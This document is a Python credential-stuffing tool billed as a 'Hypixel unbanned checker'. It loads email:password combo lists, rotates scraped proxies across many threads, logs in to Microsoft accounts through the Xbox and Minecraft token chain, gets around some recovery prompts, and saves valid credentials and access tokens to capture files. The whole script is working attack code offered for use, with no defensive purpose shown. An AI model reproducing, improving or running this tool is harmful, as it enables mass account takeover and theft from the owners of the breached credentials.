import os
import configparser
import requests
import time
import uuid
import json
import re
import concurrent.futures
import threading
import traceback
import random
import urllib3
import warnings
import sys
import socket
import socks
from urllib.parse import urlparse, parse_qs
from colorama import Fore, Style, init
from minecraft.networking.connection import Connection
from minecraft.authentication import AuthenticationToken, Profile
from minecraft.networking.packets import clientbound
from io import StringIO

init(autoreset=True)
urllib3.disable_warnings()
warnings.filterwarnings("ignore")

proxylist = []
banproxies = []
proxytype = "'4'"  # Default to proxyless

# Login constants
CLIENT_ID = "00000000402b5328"
SCOPE = "service::user.auth.xboxlive.com::MBI_SSL"
REDIRECT_URI = "https://login.live.com/oauth20_desktop.srf"
OAUTH_URL = "https://login.live.com/oauth20_authorize.srf?client_id={}&response_type=token&redirect_uri={}&scope={}&display=touch&locale=en".format(
    CLIENT_ID, REDIRECT_URI, SCOPE
)

# Statistics
hits, bad, twofa, cpm, cpm1, errors, retries, checked = 0, 0, 0, 0, 0, 0, 0, 0
screen = "'1'"
maxretries = 5

def log_exception(exc_type, exc_value, exc_tb):
    with open("logs.txt", "a", encoding="utf-8") as log_file:
        traceback.print_exception(exc_type, exc_value, exc_tb, file=log_file)

sys.excepthook = log_exception

if hasattr(threading, "excepthook"):
    def thread_excepthook(args):
        log_exception(args.exc_type, args.exc_value, args.exc_traceback)
    threading.excepthook = thread_excepthook

RESULTS_DIR = "results"

def ensure_results_folder():
    if not os.path.exists(RESULTS_DIR):
        os.makedirs(RESULTS_DIR)
    return RESULTS_DIR

def save_result(filename, line, folder=RESULTS_DIR):
    with open(os.path.join(folder, filename), "a", encoding="utf-8") as f:
        f.write(line + "\n")

def getproxy():
    if len(proxylist) == 0:
        return None
    if proxytype == "'5'": 
        proxy = random.choice(proxylist)
        return {'http': 'http://' + proxy, 'https': 'http://' + proxy}
    if proxytype != "'4'": 
        proxy = random.choice(proxylist)
        if proxytype == "'1'": 
            return {'http': 'http://' + proxy, 'https': 'http://' + proxy}
        elif proxytype == "'2'": 
            return {'http': 'socks4://' + proxy, 'https': 'socks4://' + proxy}
        elif proxytype == "'3'": 
            return {'http': 'socks5://' + proxy, 'https': 'socks5://' + proxy}
    else:
        return None

class Capture:
    def __init__(self, email, password, name, uuid, token, ban_status, ban_reason="", ban_id=""):
        self.email = email
        self.password = password
        self.name = name
        self.uuid = uuid
        self.token = token
        self.ban_status = ban_status
        self.ban_reason = ban_reason
        self.ban_id = ban_id

    def builder(self):
        message = f"Email: {self.email}\nPassword: {self.password}\nName: {self.name}\n"
        message += f"Ban Status: {self.ban_status}\n"
        if self.ban_reason:
            message += f"Ban Reason: {self.ban_reason}\n"
        if self.ban_id:
            message += f"Ban ID: {self.ban_id}\n"
        return message + "============================\n"

# MICROSOFT/XBOX AUTHENTICATION FUNCTIONS
def get_urlPost_sFTTag(session):
    for _ in range(5):
        try:
            text = session.get(OAUTH_URL, timeout=15).text
            match = re.search(r'value=\\?"(.+?)\\?"', text, re.S)
            if match:
                sFTTag = match.group(1)
                match2 = re.search(r'"urlPost":"(.+?)"', text, re.S) or re.search(r"urlPost:'(.+?)'", text, re.S)
                if match2:
                    return match2.group(1), sFTTag, session
        except Exception:
            pass
        time.sleep(1)
    raise Exception("Failed to get urlPost or sFTTag")

def get_xbox_rps(session, email, password, urlPost, sFTTag):
    for _ in range(5):
        try:
            data = {'login': email, 'loginfmt': email, 'passwd': password, 'PPFT': sFTTag}
            login_request = session.post(urlPost, data=data, headers={'Content-Type': 'application/x-www-form-urlencoded'}, allow_redirects=True, timeout=15)
            
            if '#' in login_request.url and login_request.url != OAUTH_URL:
                token = parse_qs(urlparse(login_request.url).fragment).get('access_token', ["None"])[0]
                if token != "None":
                    return token, session
            
            elif 'cancel?mkt=' in login_request.text:
                try:
                    ipt = re.search('(?<=\"ipt\" value=\").+?(?=\">)', login_request.text).group()
                    pprid = re.search('(?<=\"pprid\" value=\").+?(?=\">)', login_request.text).group()
                    uaid = re.search('(?<=\"uaid\" value=\").+?(?=\">)', login_request.text).group()
                    recovery_data = {'ipt': ipt, 'pprid': pprid, 'uaid': uaid}
                    recovery_url = re.search('(?<=id=\"fmHF\" action=\").+?(?=\" )', login_request.text).group()
                    ret = session.post(recovery_url, data=recovery_data, allow_redirects=True)
                    fin_url = re.search('(?<=\"recoveryCancel\":{\"returnUrl\":\").+?(?=\",)', ret.text).group()
                    fin = session.get(fin_url, allow_redirects=True)
                    token = parse_qs(urlparse(fin.url).fragment).get('access_token', ["None"])[0]
                    if token != "None":
                        return token, session
                except:
                    pass
            
            elif any(value in login_request.text for value in ["recover?mkt", "account.live.com/identity/confirm?mkt", "Email/Confirm?mkt", "/Abuse?mkt="]):
                return "2FA", session
            
            elif any(value in login_request.text.lower() for value in ["password is incorrect", r"account doesn\'t exist.", "sign in to your microsoft account", "tried to sign in too many times with an incorrect account or password"]):
                return "BAD", session
        
        except Exception:
            proxy = getproxy()
            if proxy:
                session.proxies = proxy if isinstance(proxy, dict) else {'http': proxy, 'https': proxy}
        
        time.sleep(1)
    return "ERROR", session

def xbox_authenticate(ms_access_token):
    url = "https://user.auth.xboxlive.com/user/authenticate"
    payload = {
        "Properties": {
            "AuthMethod": "RPS",
            "SiteName": "user.auth.xboxlive.com",
            "RpsTicket": ms_access_token
        },
        "RelyingParty": "http://auth.xboxlive.com",
        "TokenType": "JWT"
    }
    r = requests.post(url, json=payload)
    r.raise_for_status()
    data = r.json()
    xbox_token = data["Token"]
    uhs = data["DisplayClaims"]["xui"][0]["uhs"]
    return xbox_token, uhs

def xbox_xsts(xbox_token):
    url = "https://xsts.auth.xboxlive.com/xsts/authorize"
    payload = {
        "Properties": {
            "SandboxId": "RETAIL",
            "UserTokens": [xbox_token]
        },
        "RelyingParty": "rp://api.minecraftservices.com/",
        "TokenType": "JWT"
    }
    r = requests.post(url, json=payload)
    r.raise_for_status()
    data = r.json()
    xsts_token = data["Token"]
    uhs = data["DisplayClaims"]["xui"][0]["uhs"]
    return xsts_token, uhs

def get_mc_access_token(uhs, xsts_token):
    url = "https://api.minecraftservices.com/authentication/login_with_xbox"
    payload = {
        "identityToken": f"XBL3.0 x={uhs};{xsts_token}"
    }
    r = requests.post(url, json=payload)
    r.raise_for_status()
    return r.json()["access_token"]

def get_mc_profile(mc_access_token):
    url = "https://api.minecraftservices.com/minecraft/profile"
    headers = {"Authorization": f"Bearer {mc_access_token}"}
    r = requests.get(url, headers=headers)
    if r.status_code == 404:
        raise Exception("No Minecraft profile (account never bought MC)")
    r.raise_for_status()
    data = r.json()
    return data["name"], data["id"]

# HYPIXEL BAN CHECKING
def check_hypixel_ban(mc_name, mc_uuid, mc_token, combo):
    global hits, bad, twofa
    email, password = combo.split(":", 1)
    
    auth_token = AuthenticationToken(username=mc_name, access_token=mc_token, client_token=uuid.uuid4().hex)
    auth_token.profile = Profile(id_=mc_uuid, name=mc_name)
    
    ban_status = None
    ban_reason = ""
    ban_id = ""
    
    tries = 0
    while tries < maxretries and ban_status is None:
        try:
            connection = Connection("alpha.hypixel.net", 25565, auth_token=auth_token, 
                                   initial_version=47, allowed_versions={"1.8", 47})
            
            @connection.listener(clientbound.login.DisconnectPacket, early=True)
            def login_disconnect(packet):
                nonlocal ban_status, ban_reason, ban_id
                try:
                    data = json.loads(str(packet.json_data))
                    if "Suspicious activity" in str(data):
                        ban_status = "BANNED"
                        ban_reason = "Suspicious activity has been detected on your account"
                        ban_id = data['extra'][6]['text'].strip() if len(data.get('extra', [])) > 6 else ""
                    elif "temporarily banned" in str(data):
                        ban_status = "BANNED"
                        ban_reason = data['extra'][4]['text'].strip() if len(data.get('extra', [])) > 4 else ""
                        ban_id = data['extra'][8]['text'].strip() if len(data.get('extra', [])) > 8 else ""
                    elif "You are permanently banned from this server!" in str(data):
                        ban_status = "BANNED"
                        ban_reason = data['extra'][2]['text'].strip() if len(data.get('extra', [])) > 2 else ""
                        ban_id = data['extra'][6]['text'].strip() if len(data.get('extra', [])) > 6 else ""
                    elif "The Hypixel Alpha server is currently closed!" in str(data):
                        ban_status = "UNBANNED"
                    elif "Failed cloning your SkyBlock data" in str(data):
                        ban_status = "UNBANNED"
                    else:
                        ban_status = "BANNED"
                        ban_reason = ''.join(item.get("text", "") for item in data.get("extra", []))
                except:
                    ban_status = "BANNED"
            
            @connection.listener(clientbound.play.JoinGamePacket, early=True)
            def joined_server(packet):
                nonlocal ban_status
                if ban_status is None:
                    ban_status = "UNBANNED"
            
            # Use proxy for ban checking if available
            if len(banproxies) > 0:
                proxy = random.choice(banproxies)
                if '@' in proxy:
                    atsplit = proxy.split('@')
                    socks.set_default_proxy(socks.SOCKS5, addr=atsplit[1].split(':')[0], 
                                           port=int(atsplit[1].split(':')[1]), 
                                           username=atsplit[0].split(':')[0], 
                                           password=atsplit[0].split(':')[1])
                else:
                    ip_port = proxy.split(':')
                    socks.set_default_proxy(socks.SOCKS5, addr=ip_port[0], port=int(ip_port[1]))
                socket.socket = socks.socksocket
            
            original_stderr = sys.stderr
            sys.stderr = StringIO()
            
            try:
                connection.connect()
                c = 0
                while ban_status is None and c < 1000:
                    time.sleep(.01)
                    c += 1
                connection.disconnect()
            except Exception as e:
                if "429" in str(e) or "Too Many Requests" in str(e):
                    time.sleep(2)
                elif "Cannot connect to host" in str(e):
                    ban_status = "UNKNOWN"
                else:
                    ban_status = "ERROR"
            finally:
                sys.stderr = original_stderr
                
        except Exception as e:
            if "429" in str(e) or "Too Many Requests" in str(e):
                time.sleep(2)
            else:
                ban_status = "ERROR"
        
        tries += 1
        if ban_status is None:
            time.sleep(1)
    
    if ban_status is None:
        ban_status = "TIMEOUT"
    
    return ban_status, ban_reason, ban_id

# MAIN CHECKING FUNCTION
def process_combo(combo):
    global hits, bad, twofa, checked, cpm, retries, errors
    
    try:
        email, password = combo.strip().split(":", 1)
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
        })
        
        if proxytype != "'4'":
            proxy = getproxy()
            if proxy:
                session.proxies = proxy if isinstance(proxy, dict) else {'http': proxy, 'https': proxy}
        
        # Step 1: Get Microsoft token
        urlPost, sFTTag, session = get_urlPost_sFTTag(session)
        token, session = get_xbox_rps(session, email, password, urlPost, sFTTag)
        
        if token == "BAD":
            bad += 1
            checked += 1
            cpm += 1
            if screen == "'2'": 
                print(Fore.RED + f"[BAD] {combo}")
            save_result("Bad.txt", combo)
            return
        
        if token == "2FA":
            twofa += 1
            checked += 1
            cpm += 1
            if screen == "'2'": 
                print(Fore.MAGENTA + f"[2FA] {combo}")
            save_result("2FA.txt", combo)
            return
        
        if token == "ERROR":
            errors += 1
            checked += 1
            cpm += 1
            if screen == "'2'": 
                print(Fore.YELLOW + f"[ERROR] {combo}")
            save_result("Errors.txt", combo)
            return
        
        # Step 2: Xbox authentication
        try:
            xbox_token, uhs = xbox_authenticate(token)
        except requests.exceptions.HTTPError as e:
            if e.response.status_code == 401:
                bad += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.RED + f"[BAD - Xbox Auth Failed] {combo}")
                save_result("Bad.txt", f"{combo} | Xbox auth failed (401)")
                return
            elif e.response.status_code == 429:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[RATE LIMITED] {combo}")
                save_result("RateLimited.txt", combo)
                time.sleep(5)
                return
            else:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[ERROR - Xbox Auth] {combo}")
                save_result("Errors.txt", f"{combo} | Xbox auth error: {e}")
                return
        
        # Step 3: XSTS authentication
        try:
            xsts_token, uhs = xbox_xsts(xbox_token)
        except requests.exceptions.HTTPError as e:
            if e.response.status_code == 401:
                bad += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.RED + f"[BAD - XSTS Failed] {combo}")
                save_result("Bad.txt", f"{combo} | XSTS failed (401)")
                return
            elif e.response.status_code == 429:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[RATE LIMITED] {combo}")
                save_result("RateLimited.txt", combo)
                time.sleep(5)
                return
            else:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[ERROR - XSTS] {combo}")
                save_result("Errors.txt", f"{combo} | XSTS error: {e}")
                return
        
        # Step 4: Get Minecraft token
        try:
            mc_access_token = get_mc_access_token(uhs, xsts_token)
        except requests.exceptions.HTTPError as e:
            if e.response.status_code == 403:
                bad += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.RED + f"[BAD - No Minecraft] {combo}")
                save_result("Bad.txt", f"{combo} | Not a Minecraft account (403)")
                return
            elif e.response.status_code == 429:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[RATE LIMITED] {combo}")
                save_result("RateLimited.txt", combo)
                time.sleep(5)
                return
            else:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[ERROR - MC Token] {combo}")
                save_result("Errors.txt", f"{combo} | MC token error: {e}")
                return
        
        # Step 5: Get Minecraft profile
        try:
            mc_name, mc_uuid = get_mc_profile(mc_access_token)
        except requests.exceptions.HTTPError as e:
            if e.response.status_code == 404:
                bad += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.RED + f"[BAD - No MC Profile] {combo}")
                save_result("Bad.txt", f"{combo} | No Minecraft profile (never bought MC)")
                return
            else:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[ERROR - MC Profile] {combo}")
                save_result("Errors.txt", f"{combo} | MC profile error: {e}")
                return
        except Exception as e:
            if "No Minecraft profile" in str(e):
                bad += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.RED + f"[BAD - No MC Profile] {combo}")
                save_result("Bad.txt", f"{combo} | No Minecraft profile")
                return
            else:
                errors += 1
                checked += 1
                cpm += 1
                if screen == "'2'": 
                    print(Fore.YELLOW + f"[ERROR - MC Profile] {combo}")
                save_result("Errors.txt", f"{combo} | MC profile error: {e}")
                return
        
         # Step 6: Check Hypixel ban status
        ban_status, ban_reason, ban_id = check_hypixel_ban(mc_name, mc_uuid, mc_access_token, combo)
        
        checked += 1
        cpm += 1
        
        if ban_status == "UNBANNED":
            hits += 1
            if screen == "'2'": 
                print(Fore.GREEN + f"[UNBANNED] {combo} | Name: {mc_name}")
            else:
                print(Fore.GREEN + f"[UNBANNED] {combo} | Name: {mc_name}")
            save_result("Unbanned.txt", f"{combo} | {mc_name}")
            
            # Save detailed capture
            cap = Capture(email, password, mc_name, mc_uuid, mc_access_token, "UNBANNED")
            save_result("Capture.txt", cap.builder())
        
        elif ban_status == "BANNED":
            if screen == "'2'": 
                print(Fore.RED + f"[BANNED] {combo} | Name: {mc_name} | Reason: {ban_reason}")
            else:
                print(Fore.RED + f"[BANNED] {combo} | Name: {mc_name}")
            save_result("Banned.txt", f"{combo} | {mc_name} | {ban_reason} | {ban_id}")
            
            # Save detailed capture
            cap = Capture(email, password, mc_name, mc_uuid, mc_access_token, "BANNED", ban_reason, ban_id)
            save_result("Capture.txt", cap.builder())
        
        else:
            if screen == "'2'": 
                print(Fore.YELLOW + f"[{ban_status}] {combo} | Name: {mc_name}")
            else:
                print(Fore.YELLOW + f"[{ban_status}] {combo} | Name: {mc_name}")
            save_result(f"{ban_status}.txt", f"{combo} | {mc_name}")
        
        # Small delay to avoid rate limits
        time.sleep(0.5)
        
    except Exception as e:
        error_str = str(e)
        errors += 1
        checked += 1
        cpm += 1
        
        if "429" in error_str or "Too Many Requests" in error_str:
            if screen == "'2'": 
                print(Fore.YELLOW + f"[RATE LIMITED] {combo}")
            save_result("RateLimited.txt", combo)
            time.sleep(5)
        else:
            if screen == "'2'": 
                print(Fore.RED + f"[ERROR] {combo} | {error_str[:50]}")
            save_result("Errors.txt", f"{combo} | {error_str}")

def load_combos(combo_file):
    with open(combo_file, "r", encoding="utf-8", errors="ignore") as f:
        combos = [line.strip() for line in f if ":" in line]
    return combos

def load_combos_from_folder():
    combo_folder = "combos"
    if not os.path.exists(combo_folder):
        os.makedirs(combo_folder)
        print(Fore.LIGHTRED_EX + "No combos folder found. Created one. Please add your combo files there and restart.")
        time.sleep(3)
        exit()
    
    combo_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    if not combo_files:
        print(Fore.LIGHTRED_EX + "No combo files found in combos folder. Please add some and restart.")
        time.sleep(3)
        exit()
    
    all_combos = []
    for file in combo_files:
        try:
            with open(os.path.join(combo_folder, file), 'r', encoding='utf-8', errors='ignore') as f:
                lines = f.readlines()
                all_combos.extend(lines)
        except:
            print(Fore.LIGHTRED_EX + f"Error reading file: {file}")
    
    if not all_combos:
        print(Fore.LIGHTRED_EX + "No valid combos found in any files.")
        time.sleep(3)
        exit()
    
    combos = list(set(all_combos))
    print(Fore.LIGHTBLUE_EX + f"[{str(len(all_combos) - len(combos))}] Dupes Removed.")
    print(Fore.LIGHTBLUE_EX + f"[{len(combos)}] Combos Loaded from {len(combo_files)} files.")
    return combos

def load_proxies(proxy_file):
    global proxylist
    proxylist = []
    if not os.path.isfile(proxy_file):
        print(Fore.RED + f"Proxy file not found: {proxy_file}" + Style.RESET_ALL)
        return
    with open(proxy_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            proxy = line.strip()
            if proxy:
                proxylist.append(proxy)
    print(Fore.CYAN + f"Loaded {len(proxylist)} proxies." + Style.RESET_ALL)

def load_ban_proxies(proxy_file):
    global banproxies
    banproxies = []
    if not os.path.isfile(proxy_file):
        print(Fore.YELLOW + f"Ban proxy file not found, using main proxies." + Style.RESET_ALL)
        banproxies = proxylist.copy()
        return
    with open(proxy_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            proxy = line.strip()
            if proxy:
                banproxies.append(proxy)
    print(Fore.CYAN + f"Loaded {len(banproxies)} ban proxies." + Style.RESET_ALL)

def get_proxies():
    global proxylist
    http = []
    socks4 = []
    socks5 = []
    api_http = [
        "https://api.proxyscrape.com/v3/free-proxy-list/get?request=getproxies&protocol=http&timeout=15000&proxy_format=ipport&format=text",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt"
    ]
    api_socks4 = [
        "https://api.proxyscrape.com/v3/free-proxy-list/get?request=getproxies&protocol=socks4&timeout=15000&proxy_format=ipport&format=text",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt"
    ]
    api_socks5 = [
        "https://api.proxyscrape.com/v3/free-proxy-list/get?request=getproxies&protocol=socks5&timeout=15000&proxy_format=ipport&format=text",
        "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt"
    ]
    
    for service in api_http:
        try:
            http.extend(requests.get(service, timeout=10).text.splitlines())
        except:
            pass
    
    for service in api_socks4:
        try:
            socks4.extend(requests.get(service, timeout=10).text.splitlines())
        except:
            pass
    
    for service in api_socks5:
        try:
            socks5.extend(requests.get(service, timeout=10).text.splitlines())
        except:
            pass
    
    http = list(set(http))
    socks4 = list(set(socks4))
    socks5 = list(set(socks5))
    proxylist.clear()
    
    if proxytype == "'1'":
        proxylist = http
    elif proxytype == "'2'":
        proxylist = socks4
    elif proxytype == "'3'":
        proxylist = socks5
    elif proxytype == "'5'":
        proxylist = http + socks4 + socks5
    
    print(Fore.LIGHTBLUE_EX + f'Scraped [{len(proxylist)}] proxies')

def logscreen():
    global cpm
    cmp1 = cpm
    cpm = 0
    print(f"\rChecked: {checked} | Unbanned: {hits} | Bad: {bad} | 2FA: {twofa} | CPM: {cmp1*60} | Retries: {retries} | Errors: {errors}", end='', flush=True)
    time.sleep(1)
    threading.Thread(target=logscreen).start()

def cuiscreen():
    global cpm
    os.system('cls' if os.name == 'nt' else 'clear')
    cmp1 = cpm
    cpm = 0
    
    logo = Fore.CYAN + '''
    ╔╦╗╦═╗╔╦╗╔═╗╦ ╦╔╗ ╔╦╗╔═╗╔╦╗
     ║ ╠╦╝║║║╠═╝║ ║╠╩╗ ║║╠═╣ ║ 
     ╩ ╩╚═╩ ╩╩  ╚═╝╚═╝═╩╝╩ ╩ ╩ 
    ╔═╗╔╦╗╔═╗╔═╗╔╗╔╔╦╗╦╔═╗╔═╗
    ╠═╣ ║ ║╣ ║╣ ║║║ ║ ║║  ╚═╗
    ╩ ╩ ╩ ╚═╝╚═╝╝╚╝ ╩ ╩╚═╝╚═╝
    '''
    print(logo)
    print(f" Checked: {checked}")
    print(f" Unbanned: {hits}")
    print(f" Banned: {bad}")
    print(f" 2FA: {twofa}")
    print(f" Retries: {retries}")
    print(f" Errors: {errors}")
    print(f" CPM: {cmp1*60}")
    print("\n" + "="*40)
    time.sleep(1)
    threading.Thread(target=cuiscreen).start()

def finishedscreen():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(Fore.CYAN + '''
    ╔╦╗╦═╗╔╦╗╔═╗╦ ╦╔╗ ╔╦╗╔═╗╔╦╗
     ║ ╠╦╝║║║╠═╝║ ║╠╩╗ ║║╠═╣ ║ 
     ╩ ╩╚═╩ ╩╩  ╚═╝╚═╝═╩╝╩ ╩ ╩ 
    ''')
    print(Fore.GREEN + "\nFinished Checking!")
    print()
    print(f"Total Checked: {checked}")
    print(f"Unbanned Accounts: {hits}")
    print(f"Bad/Invalid: {bad}")
    print(f"2FA Accounts: {twofa}")
    print(f"Errors: {errors}")
    print()
    print(Fore.LIGHTBLUE_EX + f"Results saved in '{RESULTS_DIR}' folder")
    print(Fore.LIGHTRED_EX + "Press any key to exit.")
    input()
    sys.exit(0)

def Main():
    global proxytype, screen, maxretries
    
    os.system('cls' if os.name == 'nt' else 'clear')
    
    print(Fore.CYAN + '''
    ╔╦╗╦═╗╔╦╗╔═╗╦ ╦╔╗ ╔╦╗╔═╗╔╦╗
     ║ ╠╦╝║║║╠═╝║ ║╠╩╗ ║║╠═╣ ║ 
     ╩ ╩╚═╩ ╩╩  ╚═╝╚═╝═╩╝╩ ╩ ╩ 
    ╔═╗╔╦╗╔═╗╔═╗╔╗╔╔╦╗╦╔═╗╔═╗
    ╠═╣ ║ ║╣ ║╣ ║║║ ║ ║║  ╚═╗
    ╩ ╩ ╩ ╚═╝╚═╝╝╚╝ ╩ ╩╚═╝╚═╝
    ''')
    
    print(Fore.GREEN + "=== HYPIXEL UNBANNED CHECKER ===" + Style.RESET_ALL)
    print(Fore.YELLOW + "Checks if Minecraft accounts are unbanned on Hypixel\n")
    
    # Load combos
    print(Fore.LIGHTBLUE_EX + "Loading combos from 'combos' folder...")
    combos = load_combos_from_folder()
    
    if len(combos) == 0:
        print(Fore.RED + "No combos to check!")
        time.sleep(3)
        exit()
    
    # Threads
    try:
        print(Fore.LIGHTBLACK_EX + "(For proxyless: 1-5 threads, With proxies: 10-100 threads)")
        threads = int(input(Fore.LIGHTBLUE_EX + "Threads: "))
    except:
        print(Fore.LIGHTRED_EX + "Must be a number!")
        time.sleep(2)
        Main()
        return
    
    # Proxy type
    print(Fore.LIGHTBLUE_EX + "Proxy Type: [1] Http/s - [2] Socks4 - [3] Socks5 - [4] None - [5] Auto Scraper")
    proxytype_input = input(Fore.LIGHTBLUE_EX + "Select proxy type (1-5): ")
    proxytype = f"'{proxytype_input}'"
    
    if proxytype_input not in ["1", "2", "3", "4", "5"]:
        print(Fore.RED + f"Invalid Proxy Type [{proxytype_input}]")
        time.sleep(2)
        Main()
        return
    
    if proxytype != "'4'" and proxytype != "'5'":
        proxy_file = input("Enter proxy file path: ").strip()
        load_proxies(proxy_file)
    
    # Ban proxy file (optional)
    use_ban_proxies = input(Fore.LIGHTBLUE_EX + "Use separate proxies for ban checking? (y/n): ").lower()
    if use_ban_proxies == 'y':
        ban_proxy_file = input("Enter ban proxy file path: ").strip()
        load_ban_proxies(ban_proxy_file)
    else:
        banproxies = proxylist.copy()
    
    # Screen type
    print(Fore.LIGHTBLUE_EX + "Screen: [1] CUI - [2] Log")
    screen_input = input(Fore.LIGHTBLUE_EX + "Select screen type (1-2): ")
    screen = f"'{screen_input}'"
    
    # Max retries
    try:
        maxretries = int(input(Fore.LIGHTBLUE_EX + "Max retries per account (3-10): "))
        maxretries = max(3, min(10, maxretries))
    except:
        maxretries = 5
    
    # Auto scrape if selected
    if proxytype == "'5'":
        print(Fore.LIGHTGREEN_EX + "Scraping proxies, please wait...")
        get_proxies()
        if use_ban_proxies != 'y':
            banproxies = proxylist.copy()
    
    # Ensure results folder
    ensure_results_folder()
    
    # Start screen
    if screen == "'1'": 
        cuiscreen()
    elif screen == "'2'": 
        logscreen()
    else: 
        cuiscreen()
    
    print(Fore.GREEN + f"\nStarting check with {len(combos)} combos and {threads} threads...")
    print(Fore.YELLOW + "Starting in 3 seconds...")
    time.sleep(3)
    
    # Process combos with thread pool
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as executor:
        futures = [executor.submit(process_combo, combo) for combo in combos]
        
        # Wait for all to complete
        for future in concurrent.futures.as_completed(futures):
            try:
                future.result()
            except Exception as e:
                errors += 1
                print(Fore.RED + f"Thread error: {e}")
    
    finishedscreen()

if __name__ == "__main__":
    try:
        Main()
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n\nInterrupted by user!")
        sys.exit(0)
    except Exception as e:
        print(Fore.RED + f"\nFatal error: {e}")
        traceback.print_exc()
        input("Press Enter to exit...")
